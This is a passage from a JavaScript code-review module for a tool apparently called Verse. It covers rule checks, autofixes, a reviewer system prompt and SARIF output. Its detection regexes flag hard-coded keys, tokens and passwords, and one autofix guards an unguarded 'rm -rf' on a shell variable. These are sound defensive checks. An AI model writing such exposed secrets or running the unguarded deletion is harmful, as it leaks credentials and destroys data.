  if (lang === 'dockerfile' && /^\s*(?:ENV|ARG)\s+[A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSWORD|PASS|PWD)[A-Z0-9_]*[= ](?!["']?\$)[^\s"'$]{4,}/i.test(r)) return true;
  if ((lang === 'shell' || lang === 'code') && /^\s*(?:export\s+)?[A-Z][A-Z0-9_]*(?:KEY|SECRET|TOKEN|PASSWORD|PASS|PWD)[A-Z0-9_]*=(?!["']?\$)[^\s"'$]{8,}/.test(r)) return true;
  return /\b[a-z][\w+.-]*:\/\/[^\s:@/'"`]+:[^\s@/'"`$]{3,}@/.test(r) && !/:\$\{|:\{\{/.test(r);
}
const ORDER = { bug: 0, risk: 1, style: 2, note: 3 };
// Files a pull-request review does not read: generated or copied files (vendored libraries under void-live-deploy/vendor/ too:
// someone else's minified build, added unchanged, run 58), data, and tests (their fixtures are bad code on purpose:
// planted fake keys, planted TODOs). Test names in every language this repo writes: test_*, *_test.py|js|mjs, *.test.js|mjs.
// archive/repos holds the early builds of Verse imported with their history (owner, 2026-10-21): kept as a record, not code the site runs.
export const REVIEW_SKIP = /^(?:archive\/repos\/.*|void-live-deploy\/(?:index|(?:verse|void))\.html|void-live-deploy\/vendor\/.*|tools\/(?:bench|grown|fringe)(?:\.best)?\.json|.*\.(?:json|md|txt|lock|svg|png|jpg|gif|ico|woff2?)|(?:.*\/)?(?:test_[^/]*|[^/]*_test\.(?:py|m?js)|[^/]*\.test\.m?js))$/;
export const skippedInReview = (path) => REVIEW_SKIP.test(String(path || ''));
// The line numbers (1-based) inside <textarea> and <pre> blocks of an HTML page, open and close lines included: they hold
// text to show (sample code, a snippet to copy), not code the page runs, so a pull-request review leaves them out.
export function textLines(src) {
  const out = new Set(); let open = null;
  src.forEach((l, i) => {
    let rest = l, inside = open !== null;
    for (;;) {
      if (open === null) { const m = rest.match(/<(textarea|pre)\b[^>]*>/i); if (!m) break; open = m[1].toLowerCase(); inside = true; rest = rest.slice(m.index + m[0].length); }
      const c = rest.search(new RegExp('</' + open + '\\s*>', 'i')); if (c < 0) break;
      rest = rest.slice(c + open.length + 3); open = null;
    }
    if (inside || open !== null) out.add(i + 1);
  });
  return out;
}

export const KIND_WORD = { bug: 'bug', risk: 'risk', style: 'style', note: 'note' };

// The quick checks: [{ line, kind, rule, message, text }] most serious first, at most `max`. `text` is the line as written, keys masked.
// The rules Verse's review learned from other reviews (tools/review-learn.mjs): first from the extras (CodeRabbit, until it stopped
// reviewing this repo on 2026-10-10: under 10 stars), then from Verse's own closer read, which is the lesson source now. The weekly
// stats (review-stats.json, shown on /code-review/) count them; a new learned rule adds a line here.
export const LEARNED = [
  { rule: 'json-array-shape', from: 'extras', pr: 142 },
  { rule: 'exec-no-timeout', from: 'extras', pr: 149 },
  { rule: 'table-no-header', from: 'extras', pr: 148 },
  { rule: 'query-in-loop', from: 'closer read', pr: 273 },
  { rule: 'where-join-empty', from: 'closer read', pr: 273 },
  { rule: 'split-to-count', from: 'closer read', pr: 258 },
];
const SAFE_FLAGS = /^[imsu]{0,4}$/;
export function compileCustomRules(list) {
  if (!Array.isArray(list) || !list.length) return [];
  const out = [];
  for (const item of list.slice(0, 50)) {
    if (!item || typeof item !== 'object') continue;
    const id = String(item.id || '').trim().slice(0, 60);
    const kind = Object.prototype.hasOwnProperty.call(ORDER, item.kind) ? item.kind : 'risk';
    const message = String(item.message || '').trim().slice(0, 240);
    const pat = typeof item.pattern === 'string' ? item.pattern : '';
    const flags = typeof item.flags === 'string' && SAFE_FLAGS.test(item.flags) ? item.flags : '';
    if (!id || !message || !pat || pat.length > 240) continue;
    let re; try { re = new RegExp(pat, flags); } catch (_) { continue; }
    const langs = Array.isArray(item.langs) && item.langs.length ? item.langs.map((l) => String(l).toLowerCase()) : ['*'];
    const useRaw = item.raw === true;
    out.push([id, kind, langs, (m, r) => re.test(useRaw ? r : m), message]);
  }
  return out;
}

export function ruleReview(code, opts = {}) {
  const raw = String(code || '').replace(/\r\n?/g, '\n').slice(0, 60000), lang = opts.lang || langOf(raw);
  const as = lang === 'code' ? 'javascript' : lang; // a snippet with no clear language gets the C-style checks (JavaScript's are the broadest)
  const rawLines = raw.split('\n'), maskedLines = mask(raw, as).split('\n'), found = [], seen = new Set();
  const extraRules = compileCustomRules(opts.customRules);
  const allRules = extraRules.length ? [...RULES, ...extraRules] : RULES;
  for (let i = 0; i < rawLines.length; i++) {
    const r = rawLines[i], m = maskedLines[i] || '';
    if (!r.trim()) continue;
    const ctx = { lang: as,
      // the whole file as written, so a rule can look up a builder a line hands its markup to
      all: () => raw,
      // the masked lines above this one, so a rule can see what was declared earlier
      prev: () => maskedLines.slice(0, i).join('\n'),
      next: (k) => { let n = 0; for (let j = i + 1; j < rawLines.length; j++) if (rawLines[j].trim() && ++n === k) return maskedLines[j] || ''; return ''; },
      // the same, as written (markup inside strings stays visible: a table built in a template string)
      nextRaw: (k) => { let n = 0; for (let j = i + 1; j < rawLines.length; j++) if (rawLines[j].trim() && ++n === k) return rawLines[j]; return ''; },
      statement: () => { let st = ''; for (let j = i; j < rawLines.length && j < i + 12; j++) { st += ' ' + (maskedLines[j] || ''); if (/;\s*$/.test(maskedLines[j] || '')) break; } return st; },
      // the same statement as written, character for character (the mask keeps lengths), so a rule can read inside a template's ${…}
      rawStatement: () => { let st = ''; for (let j = i; j < rawLines.length && j < i + 12; j++) { st += ' ' + rawLines[j]; if (/;\s*$/.test(maskedLines[j] || '')) break; } return st; },
      // the raw text of the { … } object this line sits in (up to 12 lines either way), so a rule can see sibling options on other lines
      object: () => { const lo = Math.max(0, i - 12), w = rawLines.slice(lo, i + 13).join('\n'); let at = rawLines.slice(lo, i).reduce((a, l) => a + l.length + 1, 0) + (rawLines[i].indexOf('{') >= 0 ? rawLines[i].indexOf('{') + 1 : 0), d = 0, s = 0, e = w.length;
        for (let k = at - 1; k >= 0; k--) { const c = w[k]; if (c === '}') d++; else if (c === '{') { if (!d) { s = k; break; } d--; } }
        d = 0; for (let k = s + 1; k < w.length; k++) { const c = w[k]; if (c === '{') d++; else if (c === '}') { if (!d) { e = k + 1; break; } d--; } } return w.slice(s, e); },
    };
    for (const [id, kind, langs, test, message] of allRules) {
      if (!(langs.includes('*') || langs.includes(as))) continue;
      if (!test(m, r, ctx)) continue;
      const key = id + ':' + i; if (seen.has(key)) continue; seen.add(key);
      // the same style point on many lines is said once, with the count (opts.collapse === false keeps each line: the PR review
      // filters to added lines afterwards, so a first hit on an old line must not hide the new ones)
      const same = opts.collapse !== false && found.find((f) => f.rule === id && (kind === 'style' || kind === 'note'));
      if (same) { same.also = (same.also || 0) + 1; continue; }
      const whole = redact(r.trim()); // a line longer than 160 shows its start and says so: `more`, and the page's peek button shows the rest (asked by Verse)
      found.push({ line: i + 1, kind, rule: id, message, text: whole.slice(0, 160), ...(whole.length > 160 ? { more: true } : {}) });
    }
  }
  found.sort((a, b) => ORDER[a.kind] - ORDER[b.kind] || a.line - b.line);
  return { lang, findings: found.slice(0, opts.max || 25), lines: rawLines.length };
}

// Fixes Verse can make by itself because they never change what correct code means. Each works on the masked line (strings and
// comments blanked, same length), so a match inside a string is never touched, and edits the raw line at the same position.
// Returns { code, changes: [{ line, rule, what }] }; code is unchanged when nothing applied.
export function autoFix(code, opts = {}) {
  const raw = String(code || '').replace(/\r\n?/g, '\n'), lang0 = opts.lang || langOf(raw), lang = lang0 === 'code' ? 'javascript' : lang0;
  const lines = raw.split('\n'), masked = mask(raw, lang).split('\n'), out = [], changes = [];
  const at = (r, m, re, fn) => { let res = '', last = 0; re.lastIndex = 0; let x; while ((x = re.exec(m))) { res += r.slice(last, x.index) + fn(r.slice(x.index, x.index + x[0].length), x); last = x.index + x[0].length; if (!x[0].length) re.lastIndex++; } return res + r.slice(last); };
  for (let i = 0; i < lines.length; i++) {
    let r = lines[i]; const m = masked[i] || '', before = r;
    const note = (rule, what) => changes.push({ line: out.length + 1, rule, what });
    if (JS.includes(lang)) {
      if (/^\s*debugger\s*;?\s*$/.test(m)) { note('debugger', 'removed the debugger line'); continue; }
      // == → ===, var → let and a parseInt radix stay warnings only: each can change what working code does
      // ("5" == 5 is true, a var used after its block, parseInt("0x10") is 16), and this version promises it doesn't
    }
    if (lang === 'python') {
      if (/[=!]=\s*None\b/.test(m)) { const b = r; r = at(r, m, /==\s*None\b|!=\s*None\b/g, (t) => t.startsWith('!') ? 'is not None' : 'is None'); if (r !== b) note('eq-none', '== None → is None'); }
      if (/^\s*except\s*:/.test(m)) { r = r.replace(/^(\s*)except\s*:/, '$1except Exception:'); note('bare-except', 'except: → except Exception: (Ctrl+C and exits are no longer swallowed)'); }
      if (/\byaml\.load\s*\(/.test(m) && !/Loader\s*=/.test(m)) { const b = r; r = at(r, m, /\byaml\.load\s*\(/g, () => 'yaml.safe_load('); if (r !== b) note('unsafe-load', 'yaml.load → yaml.safe_load'); }
      const d = m.match(/^(\s*)def\s+\w+\s*\((.*)\)\s*(?:->[^:]*)?:\s*$/);
      if (d && /=\s*(?:\[\s*\]|\{\s*\}|set\(\s*\)|list\(\s*\)|dict\(\s*\))\s*(?:,|$)/.test(d[2])) {
        const fixes = [];
        r = at(r, m, /(\w+)(\s*(?::\s*[^=,()]+)?=\s*)(\[\s*\]|\{\s*\}|set\(\s*\)|list\(\s*\)|dict\(\s*\))(?=\s*(?:,|\)))/g, (t, x) => { fixes.push([x[1], /^\[|^list/.test(x[3]) ? '[]' : /^set/.test(x[3]) ? 'set()' : '{}']); return x[1] + x[2] + 'None'; });
        if (fixes.length) {
          let ind = d[1] + '    '; for (let j = i + 1; j < lines.length; j++) if (lines[j].trim()) { ind = (lines[j].match(/^\s*/) || [''])[0]; break; }
          out.push(r); note('mutable-default', 'default [] / {} → None, created fresh inside');
          for (const [name, empty] of fixes) out.push(ind + name + ' = ' + empty + ' if ' + name + ' is None else ' + name);
          continue;
        }
      }
    }
    if (lang === 'shell' && /\brm\s+-[a-z]*r[a-z]*\s+"?\$\{?(\w+)\}?"?/i.test(r) && !/\$\{\w+:\?/.test(r)) {
      r = r.replace(/(\brm\s+-[a-z]*r[a-z]*\s+)"?\$\{?(\w+)\}?"?/i, '$1"${$2:?}"'); note('rm-rf-var', 'rm -rf $DIR → rm -rf "${DIR:?}" (stops if DIR is empty)');
    }
    out.push(r);
  }
  return { code: out.join('\n'), changes, lang: lang0 };
}

// The same findings as plain text (for the model, which confirms, drops or adds to them)
export function findingsText(res) {
  if (!res || !res.findings.length) return 'The quick checks found nothing.';
  return res.findings.map((f) => 'line ' + f.line + ' [' + f.kind + '] ' + f.message + (f.also ? ' (and ' + f.also + ' more like it)' : '')).join('\n');
}

export const REVIEW_SYSTEM = 'You are Verse, doing a code review for the person who pasted this code. Be the reviewer a careful senior engineer would be: find what is actually wrong before anything cosmetic. In order: bugs (wrong results, crashes, off-by-one, unhandled cases, race conditions), security holes (injection, XSS, secrets, unsafe deserialisation, missing auth checks), data loss, then performance, then readability. For each point give the line number, what is wrong in one plain sentence, why it matters, and the fix as a short corrected code block. You are also given the results of quick pattern checks: confirm the real ones, drop any that are wrong in context, and add what they missed. Never invent problems: if the code is fine, say so plainly and stop. Do not rewrite the whole program unless asked; do not lecture; no headings beyond a short list. Plain language for someone who may be learning. Keys, tokens and passwords appear as [redacted]: never ask for them. Keep it under 450 words.';
const SARIF_LEVEL = { bug: 'error', risk: 'warning', style: 'note', note: 'note' };
export function toSarif(findings, { uri = 'input', toolName = 'Verse Code Review', version = '1.0.0' } = {}) {
  const list = Array.isArray(findings) ? findings : [];
  const ruleMap = new Map();
  const results = list.map((f) => {
    const id = String(f.rule || 'verse-rule');
    if (!ruleMap.has(id)) ruleMap.set(id, { id, shortDescription: { text: String(f.message || id).slice(0, 200) }, defaultConfiguration: { level: SARIF_LEVEL[f.kind] || 'warning' } });
    return {
      ruleId: id,
      level: SARIF_LEVEL[f.kind] || 'warning',
      message: { text: String(f.message || id) },
      locations: [{ physicalLocation: { artifactLocation: { uri: String(f.uri || uri) }, region: { startLine: Math.max(1, Number(f.line) || 1) } } }],
    };
  });
  return {
    $schema: 'https://json.schemastore.org/sarif-2.1.0.json',
    version: '2.1.0',
    runs: [{ tool: { driver: { name: toolName, version, rules: [...ruleMap.values()] } }, results }],
  };
}
export { redact };
